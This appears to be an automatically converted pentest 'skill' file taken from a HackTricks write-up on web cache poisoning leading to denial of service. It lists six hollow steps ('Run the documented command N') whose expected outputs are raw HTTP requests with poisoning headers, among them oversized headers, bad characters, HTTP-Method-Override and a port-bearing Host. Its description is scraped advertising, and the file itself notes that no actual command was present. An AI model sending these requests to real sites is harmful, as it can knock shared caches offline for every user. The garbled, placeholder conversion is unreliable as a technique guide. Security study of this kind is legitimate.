---
id: challenge-cache-poisoning-to-dos-189535
name: Cache Poisoning to DoS
description: https://anasbetis023.medium.com/dont-trust-the-cache-exposing-web-cache-poisoning-and-deception-vulnerabilities-3a829f221f52 https://youst.in/posts/cache-poisoning-at-scale/?source=post\_page-----3a829f221f52-------------------------------- Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group 
category: web
triggers: [cache poisoning to dos, general, unknown, cache, poisoning, dos]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-4b114e9fb905
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Cache Poisoning to DoS

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-4b114e9fb905.json` (`TECH-8A8CC05FD14F77C6`)
**Source validation:** `imported`

## When to use

- Cache Poisoning to DoS
- general
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** GET / HTTP/1.1 Host: redacted.com X-Oversize-Hedear:Big-Value-000000000000000

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** GET / HTTP/1.1 Host: redacted.com X-Meta-Hedear:Bad Chars\n \r

### 3. Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** GET /anas/repos HTTP/2 Host: redacted.com Content-Type: HelloWorld

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: GET /app.js HTTP/2 Host: redacted.com X-Amz-Website-Location-Redirect: someThing HTTP/2 403 Forbidden Cache: hit Invalid Header

### 5. Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** GET /blogs HTTP/1.1 Host: redacted.com HTTP-Method-Override: POST

### 6. Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** GET /index.html HTTP/1.1 Host: redacted.com:1 HTTP/1.1 301 Moved Permanently Location: https://redacted.com:1/en/index.html Cache: miss

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
